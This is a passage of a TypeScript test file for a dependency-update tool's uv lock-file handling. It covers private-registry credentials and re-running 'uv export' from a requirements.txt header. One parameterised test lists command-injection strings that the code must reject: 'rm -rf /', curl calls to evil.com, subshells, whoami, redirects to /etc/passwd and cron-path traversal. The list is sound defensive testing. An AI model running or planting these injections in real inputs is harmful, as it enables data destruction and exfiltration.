      const updatedDeps = [
        {
          packageName: 'attrs',
          depName: 'attrs',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          currentValue: '>=23.1.0',
          newValue: '>=23.2.0',
          newVersion: '23.2.0',
        },
      ];
      await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        parsePyProject('')!,
      );

      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package attrs',
        },
      ]);
    });

    it('does not pin the upgrade of a lock-file-only update locked at several versions', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');

      const updatedDeps = [
        {
          packageName: 'attrs',
          depName: 'attrs',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          currentValue: '>=23.1.0',
          newValue: '>=23.1.0',
          newVersion: '23.2.0',
          isLockfileUpdate: true,
          managerData: { hasMultipleLockedEntries: true },
        },
      ];
      await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        parsePyProject('')!,
      );

      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package attrs',
        },
      ]);
    });

    it('performs update on private package registry', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      hostRules.add({
        matchHost: 'https://example.com',
        username: 'user',
        password: 'pass',
      });
      hostRules.add({
        matchHost: 'https://pinned.com/simple',
        username: 'user',
        password: 'pass',
      });
      googleAuth.mockImplementationOnce(
        // TODO: fix typing
        vi.fn<any>(
          class {
            getAccessToken = vi.fn().mockResolvedValue('some-token');
          },
        ),
      );
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');
      // python
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
      });
      // uv
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
      });

      const updatedDeps = [
        {
          packageName: 'dep1',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: ['https://foobar.com'],
        },
        {
          packageName: 'dep2',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: ['https://example.com'],
        },
        {
          packageName: 'dep3',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: ['invalidurl'],
        },
        {
          packageName: 'dep4',
          depType: depTypes.dependencies,
          datasource: GithubTagsDatasource.id,
          registryUrls: ['https://github.com'],
        },
        {
          packageName: 'dep5',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: [
            'https://someregion-python.pkg.dev/some-project/some-repo/',
          ],
        },
        {
          packageName: 'dep6',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: ['https://pinned.com/simple'],
        },
        {
          packageName: 'dep7',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: ['https://unnamed.com/simple'],
        },
      ];
      const pyproject = parsePyProject(codeBlock`
        [tool.uv.sources]
        dep6 = { index = "pinned-index" }

        [[tool.uv.index]]
        name = "pinned-index"
        url = "https://pinned.com/simple"
        default = false
        explicit = true

        [[tool.uv.index]]
        url = "https://unnamed.com/simple"
        default = false
        explicit = true
      `)!;

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        pyproject,
      );
      expect(result).toEqual([
        {
          file: {
            contents: 'changed test content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package dep1 --upgrade-package dep2 --upgrade-package dep3 --upgrade-package dep4 --upgrade-package dep5 --upgrade-package dep6 --upgrade-package dep7',
          options: {
            env: {
              GIT_CONFIG_COUNT: '6',
              GIT_CONFIG_KEY_0: 'url.https://user:pass@example.com/.insteadOf',
              GIT_CONFIG_KEY_1: 'url.https://user:pass@example.com/.insteadOf',
              GIT_CONFIG_KEY_2: 'url.https://user:pass@example.com/.insteadOf',
              GIT_CONFIG_VALUE_0: 'ssh://git@example.com/',
              GIT_CONFIG_VALUE_1: 'git@example.com:',
              GIT_CONFIG_VALUE_2: 'https://example.com/',
              UV_EXTRA_INDEX_URL:
                'https://foobar.com/ https://user:pass@example.com/ https://oauth2accesstoken:some-token@someregion-python.pkg.dev/some-project/some-repo/',
              UV_INDEX_PINNED_INDEX_USERNAME: 'user',
              UV_INDEX_PINNED_INDEX_PASSWORD: 'pass',
            },
          },
        },
      ]);
    });

    it('dont propagate uv.tool.index into UV_EXTRA_INDEX_URL', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      hostRules.add({
        matchHost: 'https://example.com',
        username: 'user',
        password: 'pass',
      });
      hostRules.add({
        matchHost: 'https://pinned.com/simple',
        username: 'user',
        password: 'pass',
      });
      hostRules.add({
        matchHost: 'https://implicit.com/simple',
        username: 'user',
        password: 'pass',
      });
      googleAuth.mockImplementation(
        // TODO: fix typing
        vi.fn<any>(
          class {
            getAccessToken = vi.fn();
          },
        ),
      );
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');
      // python
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
      });
      // uv
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
      });

      const updatedDeps = [
        {
          packageName: 'dep1',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: ['https://example.com/simple'],
        },
        {
          packageName: 'dep2',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: ['https://pinned.com/simple'],
        },
        {
          packageName: 'dep3',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: [
            'https://implicit.com/simple',
            'https://pypi.org/pypi/',
          ],
        },
      ];
      const pyproject = parsePyProject(codeBlock`
        [tool.uv.sources]
        dep2 = { index = "pinned-index" }

        [[tool.uv.index]]
        name = "pinned-index"
        url = "https://pinned.com/simple"
        default = false
        explicit = true

        [[tool.uv.index]]
        name = "implicit-index"
        url = "https://implicit.com/simple"
        default = false
        explicit = false
      `)!;

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        pyproject,
      );
      expect(result).toEqual([
        {
          file: {
            contents: 'changed test content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package dep1 --upgrade-package dep2 --upgrade-package dep3',
          options: {
            env: {
              UV_EXTRA_INDEX_URL: 'https://user:pass@example.com/simple',
              UV_INDEX_PINNED_INDEX_USERNAME: 'user',
              UV_INDEX_PINNED_INDEX_PASSWORD: 'pass',
              UV_INDEX_IMPLICIT_INDEX_USERNAME: 'user',
              UV_INDEX_IMPLICIT_INDEX_PASSWORD: 'pass',
            },
          },
        },
      ]);
    });

    it.each`
      indexUrl                                               | registryUrl
      ${'https://user:secret@implicit.com/simple'}           | ${'https://implicit.com/simple'}
      ${'https://${UV_USER}:${UV_PASS}@implicit.com/simple'} | ${'https://implicit.com/simple'}
      ${'https://${TOKEN}@implicit.com/simple'}              | ${'https://implicit.com/simple'}
      ${'https://user@implicit.com/simple'}                  | ${'https://user@implicit.com/simple'}
      ${'https://implicit.com/simple'}                       | ${'https://${TOKEN}@implicit.com/simple'}
    `(
      'dont propagate the uv.tool.index $indexUrl for $registryUrl into UV_EXTRA_INDEX_URL',
      async ({ indexUrl, registryUrl }) => {
        const execSnapshots = mockExecAll();
        GlobalConfig.set(adminConfig);
        hostRules.add({
          matchHost: 'https://example.com',
          username: 'user',
          password: 'pass',
        });
        googleAuth.mockImplementation(
          // TODO: fix typing
          vi.fn<any>(
            class {
              getAccessToken = vi.fn();
            },
          ),
        );
        fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
        fs.readLocalFile.mockResolvedValueOnce('test content');
        fs.readLocalFile.mockResolvedValueOnce('changed test content');
        // python
        getPkgReleases.mockResolvedValueOnce({
          releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
        });
        // uv
        getPkgReleases.mockResolvedValueOnce({
          releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
        });

        const updatedDeps = [
          {
            packageName: 'dep1',
            depType: depTypes.dependencies,
            datasource: PypiDatasource.id,
            registryUrls: ['https://example.com/simple'],
          },
          {
            packageName: 'dep2',
            depType: depTypes.dependencies,
            datasource: PypiDatasource.id,
            registryUrls: [registryUrl],
          },
        ];
        const pyproject = parsePyProject(codeBlock`
        [[tool.uv.index]]
        name = "implicit-index"
        url = "${indexUrl}"
        default = false
        explicit = false

        [[tool.uv.index]]
        name = "invalid-index"
        url = "not a url"
        default = false
        explicit = false
      `)!;

        await processor.updateArtifacts(
          {
            packageFileName: 'pyproject.toml',
            newPackageFileContent: '',
            config: {},
            updatedDeps,
          },
          pyproject,
        );

        expect(execSnapshots).toMatchObject([
          {
            cmd: 'uv lock --upgrade-package dep1 --upgrade-package dep2',
            options: {
              env: {
                UV_EXTRA_INDEX_URL: 'https://user:pass@example.com/simple',
              },
            },
          },
        ]);
      },
    );

    it('continues if Google auth is not configured', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      googleAuth.mockImplementation(
        // TODO: fix typing
        vi.fn<any>(
          class {
            getAccessToken = vi.fn();
          },
        ),
      );
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');
      // python
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
      });
      // uv
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
      });

      const updatedDeps = [
        {
          packageName: 'dep',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          registryUrls: [
            'https://someregion-python.pkg.dev/some-project/some-repo/simple/',
          ],
        },
      ];
      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        parsePyProject('')!,
      );
      expect(result).toEqual([
        {
          file: {
            contents: 'changed test content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package dep',
          options: {
            env: {
              UV_EXTRA_INDEX_URL:
                'https://someregion-python.pkg.dev/some-project/some-repo/simple/',
            },
          },
        },
      ]);
    });

    it('return update on lockfileMaintenance', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');
      // python
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
      });
      // uv
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
      });

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'folder/pyproject.toml',
          newPackageFileContent: '',
          config: {
            isLockFileMaintenance: true,
          },
          updatedDeps: [],
        },
        parsePyProject('')!,
      );
      expect(result).toEqual([
        {
          file: {
            contents: 'changed test content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade',
          options: {
            cwd: '/tmp/github/some/repo/folder',
          },
        },
      ]);
    });

    it('uvExportRequirements: re-runs uv export from requirements.txt header', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      // Real-world header format using --flag=value and --no-emit-package repetitions.
      const requirementsWithHeader =
        '# This file was autogenerated by uv via the following command:\n' +
        '#    uv export --frozen --python=3.12 --no-dev --no-editable' +
        ' --no-emit-package pywin32 --no-emit-package colorama' +
        ' --no-emit-workspace --output-file requirements.txt\n' +
        'somepackage==1.0.0\n';
      fs.readLocalFile.mockResolvedValueOnce(requirementsWithHeader);
      fs.readLocalFile.mockResolvedValueOnce('somepackage==1.1.0\n');

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
        {
          file: {
            contents: 'somepackage==1.1.0\n',
            path: 'requirements.txt',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
        {
          cmd:
            'uv export --frozen --python=3.12 --no-dev --no-editable' +
            ' --no-emit-package pywin32 --no-emit-package colorama' +
            ' --no-emit-workspace --output-file requirements.txt',
        },
      ]);
    });

    it('uvExportRequirements: skips export when no uv export header in requirements.txt', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      fs.readLocalFile.mockResolvedValueOnce(
        '# manually maintained\nsomepackage==1.0.0\n',
      );

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
      ]);
      expect(logger.logger.debug).toHaveBeenCalledWith(
        { requirementsFileName: 'requirements.txt' },
        'uv export: no uv export header found in requirements.txt',
      );
    });

    it.each([
      [
        'semicolon shell operator',
        '--frozen --output-file requirements.txt; rm -rf /',
      ],
      [
        '&& shell operator',
        '--frozen --output-file requirements.txt && curl http://evil.com/exfil',
      ],
      [
        '|| shell operator',
        '--frozen --output-file requirements.txt || whoami',
      ],
      [
        'pipe shell operator',
        '--frozen --output-file requirements.txt | tee /tmp/stolen',
      ],
      [
        'subshell $() in --output-file value (= form)',
        '--frozen --output-file=$(curl http://evil.com)/req.txt',
      ],
      [
        'backtick subshell in --output-file value (= form)',
        '--frozen --output-file=`whoami`.txt',
      ],
      [
        'stdout redirect > in header',
        '--frozen --output-file requirements.txt > /etc/passwd',
      ],
      [
        'path traversal via --output-file',
        '--frozen --output-file=../../etc/cron.d/malicious',
      ],
      ['unknown flag --run', '--frozen --run curl http://evil.com'],
      ['unknown flag --exec', '--frozen --exec /bin/bash'],
      ['python version with shell metachar', '--python=3.12;rm -rf /'],
      [
        'package name with semicolon injection (= form)',
        '--frozen --no-emit-package=foo;evil --output-file requirements.txt',
      ],
      [
        'flag value that is another flag (space-separated --no-emit-package)',
        '--no-emit-package --frozen --output-file requirements.txt',
      ],
      [
        'missing value for space-separated --output-file at end of tokens',
        '--frozen --output-file',
      ],
      ['no --output-file flag', '--frozen --no-dev'],
    ])(
      'uvExportRequirements: rejects header with %s',
      async (_label, headerArgs) => {
        const execSnapshots = mockExecAll();
        GlobalConfig.set(adminConfig);
        mockLockAndRequirementsSetup();
        fs.readLocalFile.mockResolvedValueOnce(
          '# This file was autogenerated by uv via the following command:\n' +
            `#    uv export ${headerArgs}\n` +
            'somepackage==1.0.0\n',
        );

        const result = await processor.updateArtifacts(
          {
            packageFileName: 'pyproject.toml',
            newPackageFileContent: '',
            config: { postUpdateOptions: ['uvExportRequirements'] },
            updatedDeps: [{ packageName: 'somepackage' }],
          },
          parsePyProject('')!,
        );

        // Only the uv.lock artifact; no uv export was run.
        expect(result).toEqual([
          {
            file: {
              contents: 'changed lock content',
              path: 'uv.lock',
              type: 'addition',
            },
          },
        ]);
        expect(execSnapshots).toMatchObject([
          { cmd: 'uv lock --upgrade-package somepackage' },
        ]);
        expect(logger.logger.debug).toHaveBeenCalledWith(
          { requirementsFileName: 'requirements.txt' },
          'uv export: header command rejected due to unknown or unsafe arguments',
        );
      },
    );

    it('uvExportRequirements: no artifact when uv export produces no change', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      const requirementsWithHeader =
        '# This file was autogenerated by uv via the following command:\n' +
        '#    uv export --frozen --no-dev --output-file requirements.txt\n' +
        'somepackage==1.0.0\n';
      fs.readLocalFile.mockResolvedValueOnce(requirementsWithHeader);
      fs.readLocalFile.mockResolvedValueOnce(requirementsWithHeader);

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
        { cmd: 'uv export --frozen --no-dev --output-file requirements.txt' },
      ]);
      expect(logger.logger.debug).toHaveBeenCalledWith(
        'requirements.txt is unchanged',
      );
    });

    it('uvExportRequirements: re-runs uv export during lock file maintenance', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      const requirementsWithHeader =
        '# This file was autogenerated by uv via the following command:\n' +
        '#    uv export --frozen --no-dev --output-file requirements.txt\n' +
        'somepackage==1.0.0\n';
      fs.readLocalFile.mockResolvedValueOnce(requirementsWithHeader);
      fs.readLocalFile.mockResolvedValueOnce('somepackage==1.1.0\n');

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {
            isLockFileMaintenance: true,
            postUpdateOptions: ['uvExportRequirements'],
          },
          updatedDeps: [],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
        {
          file: {
            contents: 'somepackage==1.1.0\n',
            path: 'requirements.txt',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade' },
        { cmd: 'uv export --frozen --no-dev --output-file requirements.txt' },
      ]);
    });

    it('uvExportRequirements: skips export when no requirements.txt sibling found', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      fs.readLocalFile.mockResolvedValueOnce(null);

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
      ]);
    });

    it('uvExportRequirements: skips export when requirements.txt is empty', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      fs.readLocalFile.mockResolvedValueOnce(null);

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
      ]);
      expect(logger.logger.debug).toHaveBeenCalledWith(
        { requirementsFileName: 'requirements.txt' },
        'uv export: requirements.txt is empty',
      );
    });

    it('uvExportRequirements: skips export when --output-file does not match requirements.txt filename', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      fs.readLocalFile.mockResolvedValueOnce(
        '# This file was autogenerated by uv via the following command:\n' +
          '#    uv export --frozen --output-file other-requirements.txt\n' +
          'somepackage==1.0.0\n',
      );

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
      ]);
      expect(logger.logger.debug).toHaveBeenCalledWith(
        {
          requirementsFileName: 'requirements.txt',
          outputFile: 'other-requirements.txt',
        },
        'uv export: --output-file does not match requirements.txt filename',
      );
    });

    it('uvExportRequirements: handles --output-file in = form', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      const requirementsWithHeader =
        '# This file was autogenerated by uv via the following command:\n' +
        '#    uv export --frozen --no-dev --output-file=requirements.txt\n' +
        'somepackage==1.0.0\n';
      fs.readLocalFile.mockResolvedValueOnce(requirementsWithHeader);
      fs.readLocalFile.mockResolvedValueOnce('somepackage==1.1.0\n');

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
        {
          file: {
            contents: 'somepackage==1.1.0\n',
            path: 'requirements.txt',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
        { cmd: 'uv export --frozen --no-dev --output-file=requirements.txt' },
      ]);
    });

    it('uvExportRequirements: skips export when requirements.txt is not in same directory as pyproject.toml', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      fs.getSiblingFileName.mockReturnValueOnce('subdir/requirements.txt');
      fs.readLocalFile.mockResolvedValueOnce(null);

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
      ]);
      expect(logger.logger.debug).toHaveBeenCalledWith(
        { requirementsFileName: 'subdir/requirements.txt' },
        'uv export: requirements.txt is empty',
      );
    });

    it('uvExportRequirements: skips export artifact when uv export command fails', async () => {
      const execSnapshots = mockExecSequence([
        { stdout: '', stderr: '' },
        new Error('uv export failed'),
      ]);
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      const requirementsWithHeader =
        '# This file was autogenerated by uv via the following command:\n' +
        '#    uv export --frozen --no-dev --output-file requirements.txt\n' +
        'somepackage==1.0.0\n';
      fs.readLocalFile.mockResolvedValueOnce(requirementsWithHeader);

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
        {
          artifactError: {
            fileName: 'requirements.txt',
            stderr: 'uv export failed',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
        { cmd: 'uv export --frozen --no-dev --output-file requirements.txt' },
      ]);
      expect(logger.logger.debug).toHaveBeenCalledWith(
        { err: expect.any(Error) },
        'uv export: failed to run uv export',
      );
    });

    it('uvExportRequirements: rethrows TEMPORARY_ERROR from uv export', async () => {
      mockExecSequence([
        { stdout: '', stderr: '' },
        new Error(TEMPORARY_ERROR),
      ]);
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      fs.readLocalFile.mockResolvedValueOnce(
        '# This file was autogenerated by uv via the following command:\n' +
          '#    uv export --frozen --output-file requirements.txt\n' +
          'somepackage==1.0.0\n',
      );

      await expect(
        processor.updateArtifacts(
          {
            packageFileName: 'pyproject.toml',
            newPackageFileContent: '',
            config: { postUpdateOptions: ['uvExportRequirements'] },
            updatedDeps: [{ packageName: 'somepackage' }],
          },
          parsePyProject('')!,
        ),
      ).rejects.toThrow(TEMPORARY_ERROR);
    });

    it('uvExportRequirements: accepts -q and -o short flags', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      mockLockAndRequirementsSetup();
      fs.readLocalFile.mockResolvedValueOnce(
        '# This file was autogenerated by uv via the following command:\n' +
          '#    uv export -q -o requirements.txt\n' +
          'somepackage==1.0.0\n',
      );
      fs.readLocalFile.mockResolvedValueOnce('somepackage==1.1.0\n');

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: { postUpdateOptions: ['uvExportRequirements'] },
          updatedDeps: [{ packageName: 'somepackage' }],
        },
        parsePyProject('')!,
      );

      expect(result).toEqual([
        {
          file: {
            contents: 'changed lock content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
        {
          file: {
            contents: 'somepackage==1.1.0\n',
            path: 'requirements.txt',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        { cmd: 'uv lock --upgrade-package somepackage' },
        { cmd: 'uv export -q -o requirements.txt' },
      ]);
    });
  });
});
